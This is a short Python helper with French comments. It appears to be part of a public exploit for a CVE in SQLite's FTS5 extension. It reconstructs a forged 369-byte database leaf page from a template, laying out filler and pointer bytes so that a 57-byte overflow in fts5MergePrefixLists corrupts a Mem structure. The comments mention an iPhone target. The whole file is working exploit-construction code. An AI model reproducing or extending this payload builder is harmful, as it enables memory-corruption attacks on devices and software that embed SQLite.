#!/usr/bin/env python3
"""gen_vec1_512.py - greffon de remplacement pour build_acol2721.py.

Le depot public acheong08/CVE-2026-145459 importe `build_leaf_split` depuis
`gen_vec1_512` (fichier absent du depot public).  La feuille forgee de 369 o
est ici reconstruite depuis le gabarit extrait de db_final_dlopen.db
(data/leaf_template.hex), dont la structure a ete verifiee (rapport §2) :

    feuille = gabarit[:231] + filler[0:30] + 01 26 + up[0:19] + gabarit[282:]

et le debordement de 57 o de fts5MergePrefixLists copie exactement
feuille[225:282] (donc filler + 01 26 + up a l'offset 6 du Mem).

M = 27, filler = 30 o, up = 19 o (mode « split ») : seuls ces parametres
correspondent au gabarit.  Aucun test iPhone.
"""
from pathlib import Path

_TEMPLATE = Path(__file__).resolve().parent.parent / "data" / "leaf_template.hex"
_LEAF = bytes.fromhex(_TEMPLATE.read_text().strip())
assert len(_LEAF) == 369
assert _LEAF[261:263] == bytes([0x01, 0x26])


def build_leaf_split(M, filler, up):
    assert M == 27, "gabarit construit pour M=27"
    assert len(filler) == 30 and len(up) == 19, (len(filler), len(up))
    return _LEAF[:231] + bytes(filler) + bytes([0x01, 0x26]) + bytes(up) + _LEAF[282:]
